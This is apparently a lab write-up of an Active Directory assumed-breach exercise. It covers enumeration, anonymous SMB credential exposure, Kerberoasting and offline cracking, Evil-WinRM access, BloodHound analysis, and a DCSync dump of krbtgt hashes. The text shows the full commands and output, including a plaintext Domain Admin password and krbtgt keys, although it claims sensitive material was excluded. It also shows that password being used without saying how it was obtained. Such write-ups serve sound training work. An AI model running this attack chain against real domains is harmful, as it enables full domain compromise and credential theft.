# Active Directory Assumed Breach - DRY.MARTINI.BARS

## 1. Overview

The objective was to get the krbtgt hash.


### Tools Used

- Nmap
- SMBClient
- NetExec
- LDAPSearch
- Impacket
- John the Ripper
- BloodHound
- SharpHound
- Evil-WinRM

> Note: The lab was restarted during the exercise, resulting in changes to the DC IP address. Use the IP assigned during your own lab session.

---

## 2. Initial Reconnaissance

### 2.1 Nmap Scan

Started with service and OS detection:

```bash
nmap -sV -O -sS <DC_IP>
```

The scan identified the following open ports:

| Port | Service | Description |
|---|---|---|
| 53 | DNS | Domain name resolution |
| 88 | Kerberos | Active Directory authentication |
| 135 | MSRPC | Windows RPC |
| 139 | NetBIOS | SMB-related communication |
| 389 | LDAP | Directory services |
| 445 | SMB | File sharing |
| 464 | Kerberos | Password change service |
| 593 | RPC over HTTP | Windows RPC |
| 636 | LDAPS | LDAP over TLS |
| 3268 | Global Catalog | Forest-wide directory queries |
| 3269 | Global Catalog SSL | Encrypted Global Catalog |
| 3389 | RDP | Remote Desktop |
| 5985 | WinRM | Windows Remote Management |

The scan identified the target as a Windows domain controller named `DC01`, belonging to `DRY.MARTINI.BARS`.

**Observation:** The combination of DNS, Kerberos, LDAP, SMB, and Global Catalog services strongly indicated an Active Directory environment.

---

## 3. LDAP Enumeration

Performed an anonymous LDAP RootDSE query:

```bash
ldapsearch -x -H ldap://<DC_IP> -s base
```

The query returned useful domain information.

Important attributes:

| Attribute | Value |
|---|---|
| rootDomainNamingContext | DC=DRY,DC=MARTINI,DC=BARS |
| defaultNamingContext | DC=DRY,DC=MARTINI,DC=BARS |
| dnsHostName | DC01.DRY.MARTINI.BARS |
| ldapServiceName | DRY.MARTINI.BARS |
| isGlobalCatalogReady | TRUE |

RootDSE provides information about the LDAP server, including naming contexts, domain information, and supported LDAP capabilities.

---

## 4. SMB Enumeration

### 4.1 Anonymous Share Enumeration

Enumerated SMB shares without credentials:

```bash
smbclient -L //<DC_IP>/ -N
```

The following shares were discovered:

| Share | Description |
|---|---|
| ADMIN$ | Remote administration |
| C$ | Default administrative share |
| IPC$ | Inter-process communication |
| NETLOGON | Domain logon scripts |
| notes | Custom share |
| SYSVOL | Group Policy and domain files |

The `notes` share was accessible anonymously.

### 4.2 Accessing the Notes Share

Connected to the share:

```bash
smbclient //<DC_IP>/notes -N
```

Retrieved the file:

```text
ls
get notes.txt
exit
```

The downloaded `notes.txt` contained credentials of user 'mprice'

**Finding:** An anonymously accessible SMB share exposed credentials that could be used for domain authentication.

### 4.3 Validating Credentials

Tested the discovered credentials using NetExec:

Enumerated share permissions:

```bash
nxc smb <DC_IP> -u 'mprice' -p '<PASSWORD>' --shares
```

The account had:

- Read access to IPC$
- Read access to NETLOGON
- Read access to SYSVOL
- Read and write access to notes

---

## 5. LDAP Authentication Troubleshooting

Attempted authenticated LDAP enumeration:

```bash
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>'
```

The LDAP authentication attempt failed.

The server returned a `strongerAuthRequired` error, indicating that LDAP integrity protection was required.

### 5.1 Impacket Version Issue

Initially, the installed Impacket version failed to establish the LDAP connection.

Debug output showed:

```text
Connecting to port 389, SSL False
LDAP bind failed
Trying LDAPS on port 636
```

The LDAPS connection was subsequently reset during the TLS handshake.

The issue appeared to be related to the older Impacket version and its LDAP-to-LDAPS fallback behavior.

### 5.2 Updating Impacket

Instead of modifying Kali's system Python installation, created an isolated Python virtual environment and installed the latest Impacket development version.

The updated version reported:

```text
Connecting to <DC_IP>, port 389, SSL False, signing True
```

LDAP queries were now successful.

### 5.3 Understanding LDAP Signing and LDAPS

| Feature | Purpose |
|---|---|
| LDAP Signing | Provides integrity protection for LDAP messages |
| LDAPS | Encrypts LDAP communication using TLS |
| LDAP Channel Binding | Binds authentication to the TLS session |

These mechanisms are related but are not interchangeable.

### 5.4 Testing LDAPS

Tested the LDAPS endpoint independently:

```bash
openssl s_client -connect <DC_IP>:636 \
-servername DC01.DRY.MARTINI.BARS
```

The connection was established at the TCP level, but the server reset the connection before returning a TLS certificate.

```text
CONNECTED
write:errno=104
no peer certificate available
SSL handshake has read 0 bytes
```

**Conclusion:** Port 636 was reachable, but a successful TLS handshake was not established.

**Lesson learned:** An open port does not necessarily mean the corresponding application-layer service is functioning correctly.

---

## 6. Kerberoasting

### 6.1 Enumerating SPNs

After updating Impacket, used `GetUserSPNs` to enumerate service accounts.

```bash
impacket-GetUserSPNs \
'DRY.MARTINI.BARS/<USERNAME>' \
-dc-ip <DC_IP> \
-request
```

The output identified a service account:

```bash
Impacket v0.14.0.dev0+20261202.20803.80e06f07 - Copyright Fortra, LLC and its affiliated companies 

[+] Impacket Library Installation Path: /home/venom/impacket-venv/lib/python3.14/site-packages/impacket
Password:
[+] Connecting to 10.0.21.49, port 389, SSL False, signing True
[+] Total of records returned 4
ServicePrincipalName         Name        MemberOf                                                         PasswordLastSet                   LastLogon  Delegation 
---------------------------  ----------  ---------------------------------------------------------------  --------------------------------  ---------  ----------
HTTP/athena.dry.martini.bar  ATHENA_SVC  CN=Remote Management Users,CN=Builtin,DC=DRY,DC=MARTINI,DC=BARS  2026-01-20 18:20:32.856622+00:00  <never>               



[-] CCache file is not found. Skipping...
[+] The specified path is not correct or the KRB5CCNAME environment variable is not defined
[+] Trying to connect to KDC at 10.0.21.49:88
[+] Trying to connect to KDC at 10.0.21.49:88
[+] Server time (UTC): 2026-12-02 09:38:00
[+] TGT: Kerberos SessionError: KDC_ERR_ETYPE_NOSUPP(KDC has no support for encryption type)
[+] Trying to connect to KDC at 10.0.21.49:88
[+] Trying to connect to KDC at 10.0.21.49:88
[+] Trying to connect to KDC at 10.0.21.49:88
$krb5tgs$23$*ATHENA_SVC$DRY.MARTINI.BARS$DRY.MARTINI.BARS/ATHENA_SVC*$aa85b....a84337
```

### 6.2 Offline Password Cracking

The captured hash was saved locally.

Used John the Ripper with the RockYou wordlist:

```bash
john --format=krb5tgs --wordlist=/usr/share/wordlists/rockyou.txt hashvj.txt 

Using default input encoding: UTF-8
Loaded 1 password hash (krb5tgs, Kerberos 5 TGS etype 23 [MD4 HMAC-MD5 RC4])
Will run 8 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
<Redacted Password>    (?)     
1g 0:00:00:04 DONE (2026-12-02 15:26) 0.2493g/s 3247Kp/s 3247Kc/s 3247KC/s 1elexus..1desmemoriado
Use the "--show" option to display all of the cracked passwords reliably
Session completed. 
```
The password was successfully recovered in the lab.

---


## 7 Establishing an Evil-WinRM Session

```bash
evil-winrm -i <DC_IP> -u 'ATHENA_SVC' -p '<PASSWORD>'
```

Verified the current identity:

```powershell
Evil-WinRM shell v3.7
                                        
Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline
                                        
Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion
                                        
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\ATHENA_SVC\Documents> whoami
dry\athena_svc
```

### 7.1 Checking Group Membership

```powershell
whoami /groups
```

The account was a member of:

- Remote Desktop Users
- Remote Management Users
- Users
- Authenticated Users

It was not a member of Domain Admins.

### 7.2 Checking Privileges

```powershell
whoami /priv
```

The output included:

- SeMachineAccountPrivilege
- SeChangeNotifyPrivilege
- SeIncreaseWorkingSetPrivilege

**Important:** Having WinRM access does not automatically make an account a local administrator or Domain Admin.

---

## 8. BloodHound Enumeration

The Linux-based BloodHound collector was initially attempted from Kali.

However, LDAP signing and LDAPS connectivity issues prevented successful collection.

Instead, used SharpHound, the Windows-based BloodHound collector.

### 8.1 BloodHound Setup

Installed and initialized BloodHound on Kali.

```bash
sudo bloodhound-setup
```

Started the service:

```bash
sudo bloodhound-start
```

The BloodHound interface was accessible locally.

### 8.2 SharpHound Download

Downloaded SharpHound from the official repository:

https://github.com/SpecterOps/SharpHound/releases

Extracted the Windows executable on Kali.

### 8.3 Uploading SharpHound Through Evil-WinRM

Started Evil-WinRM from the directory containing `SharpHound.exe`.

Uploaded the executable:

```powershell
upload SharpHound.exe
```

The upload was successful.

**Troubleshooting encountered:**

- Evil-WinRM was resolving the local path relative to its configured upload directory.

### 8.4 Running SharpHound

Executed the collector from the Windows session:

```powershell
Start-Process SharpHound.exe
```

The collector generated a BloodHound ZIP archive.

Downloaded the archive through Evil-WinRM:

```powershell
download <COLLECTION_ZIP>
```

Imported the resulting ZIP into BloodHound.

---

## 9. BloodHound Findings

BloodHound revealed another account:

`athena.t0`

The account was a member of the `Domain Admins` group.

![BloodHound Findings](./bloodhound%20ss.png)

It also showed that both `ATHENA_SVC` and `athena.t0` had PowerShell Remoting access to the domain controller.


### Important distinction

| Capability | Meaning |
|---|---|
| PSRemote access | Ability to establish a PowerShell Remoting session |
| Domain Admin membership | Membership in a highly privileged domain group |

PSRemote access does not automatically imply Domain Admin privileges.

The BloodHound findings suggested that `athena.t0` was a significantly more privileged account.

---

## 10. Accessing the Domain Admin Account

Established a WinRM session using the discovered account:

```bash
evil-winrm -i 10.0.21.49 -u 'athena.t0' -p '1dirtymartini'
```

### 10.1 Verifying Group Membership

Executed:

```powershell
whoami /groups
```

Output
```powershell
*Evil-WinRM* PS C:\Users\athena.t0\Documents> whoami /groups

GROUP INFORMATION
-----------------

Group Name                                 Type             SID                                           Attributes
========================================== ================ ============================================= ===============================================================
Everyone                                   Well-known group S-1-1-0                                       Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Desktop Users               Alias            S-1-5-32-555                                  Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Management Users            Alias            S-1-5-32-580                                  Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                              Alias            S-1-5-32-545                                  Mandatory group, Enabled by default, Enabled group
BUILTIN\Pre-Windows 2000 Compatible Access Alias            S-1-5-32-554                                  Mandatory group, Enabled by default, Enabled group
BUILTIN\Administrators                     Alias            S-1-5-32-544                                  Mandatory group, Enabled by default, Enabled group, Group owner
NT AUTHORITY\NETWORK                       Well-known group S-1-5-2                                       Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users           Well-known group S-1-5-11                                      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization             Well-known group S-1-5-15                                      Mandatory group, Enabled by default, Enabled group
DRY\Domain Admins                          Group            S-1-5-21-3716536509-2861296316-2740169710-512 Mandatory group, Enabled by default, Enabled group
DRY\Denied RODC Password Replication Group Alias            S-1-5-21-3716536509-2861296316-2740169710-572 Mandatory group, Enabled by default, Enabled group, Local Group
NT AUTHORITY\NTLM Authentication           Well-known group S-1-5-64-10                                   Mandatory group, Enabled by default, Enabled group
Mandatory Label\High Mandatory Level       Label            S-1-16-12288
*Evil-WinRM* PS C:\Users\athena.t0\Documents> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                            Description                                                        State
========================================= ================================================================== =======
SeIncreaseQuotaPrivilege                  Adjust memory quotas for a process                                 Enabled
SeMachineAccountPrivilege                 Add workstations to domain                                         Enabled
SeSecurityPrivilege                       Manage auditing and security log                                   Enabled
SeTakeOwnershipPrivilege                  Take ownership of files or other objects                           Enabled
SeLoadDriverPrivilege                     Load and unload device drivers                                     Enabled
SeSystemProfilePrivilege                  Profile system performance                                         Enabled
SeSystemtimePrivilege                     Change the system time                                             Enabled
SeProfileSingleProcessPrivilege           Profile single process                                             Enabled
SeIncreaseBasePriorityPrivilege           Increase scheduling priority                                       Enabled
SeCreatePagefilePrivilege                 Create a pagefile                                                  Enabled
SeBackupPrivilege                         Back up files and directories                                      Enabled
SeRestorePrivilege                        Restore files and directories                                      Enabled
SeShutdownPrivilege                       Shut down the system                                               Enabled
SeDebugPrivilege                          Debug programs                                                     Enabled
SeSystemEnvironmentPrivilege              Modify firmware environment values                                 Enabled
SeChangeNotifyPrivilege                   Bypass traverse checking                                           Enabled
SeRemoteShutdownPrivilege                 Force shutdown from a remote system                                Enabled
SeUndockPrivilege                         Remove computer from docking station                               Enabled
SeEnableDelegationPrivilege               Enable computer and user accounts to be trusted for delegation     Enabled
SeManageVolumePrivilege                   Perform volume maintenance tasks                                   Enabled
SeImpersonatePrivilege                    Impersonate a client after authentication                          Enabled
SeCreateGlobalPrivilege                   Create global objects                                              Enabled
SeIncreaseWorkingSetPrivilege             Increase a process working set                                     Enabled
SeTimeZonePrivilege                       Change the time zone                                               Enabled
SeCreateSymbolicLinkPrivilege             Create symbolic links                                              Enabled
SeDelegateSessionUserImpersonatePrivilege Obtain an impersonation token for another user in the same session Enabled

```

### 10.2 Checking Privileges

Executed:

```powershell
whoami /priv
```

The output included several powerful privileges:

- SeDebugPrivilege
- SeBackupPrivilege
- SeRestorePrivilege
- SeImpersonatePrivilege
- SeSecurityPrivilege
- SeTakeOwnershipPrivilege
- SeLoadDriverPrivilege

This confirmed that the account had a substantially more privileged security token than `ATHENA_SVC`.

---

## 11. Domain Compromise Validation

The final validation involved testing directory replication access using Impacket.

The tool reported that it used the DRSUAPI method to retrieve the requested `krbtgt` account material.

Output:
```powershell
 impacket-secretsdump DRY.MARTINI.BARS/athena.t0:1dirtymartini@10.0.21.49 -just-dc-user krbtgt
Impacket v0.13.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:22ebc290e67668629c8d0812662a9c51:::
[*] Kerberos keys grabbed
krbtgt:aes256-cts-hmac-sha1-96:b2679af0c2283eff6926eda9fcdac99c7bc2b118158df3934a33d5f4f50baed3
krbtgt:aes128-cts-hmac-sha1-96:bfb79c68ae71254e572fd65dd34f5b5c
krbtgt:0x17:22ebc290e67668629c8d0812662a9c51
[*] Cleaning up... 
```
---

## 12. Troubleshooting Summary

| Issue | Observation | Lesson |
|---|---|---|
| LDAP authentication failed | strongerAuthRequired | LDAP integrity protection was required |
| Impacket LDAP failure | Older version fell back to LDAPS | Updated Impacket and verified signing support |
| LDAPS connection reset | No peer certificate received | TCP reachability does not guarantee working LDAPS |
| BloodHound.py failed | LDAP signing and LDAPS issues | Used Windows-based SharpHound collector |
| SharpHound upload failed | Incorrect local source path | Started Evil-WinRM from the correct local directory |
| WinRM privilege confusion | Service account had remote access but was not Domain Admin | Verify group membership and privileges separately |

---

## 13. References

- [Impacket](https://github.com/fortra/impacket)
- [NetExec](https://github.com/Pennyw0rth/NetExec)
- [BloodHound](https://github.com/SpecterOps/BloodHound)
- [SharpHound](https://github.com/SpecterOps/SharpHound)
- [Evil-WinRM](https://github.com/Hackplayers/evil-winrm)
- [John the Ripper](https://www.openwall.com/john/)


> This writeup documents an authorized lab exercise. Sensitive authentication material has been excluded.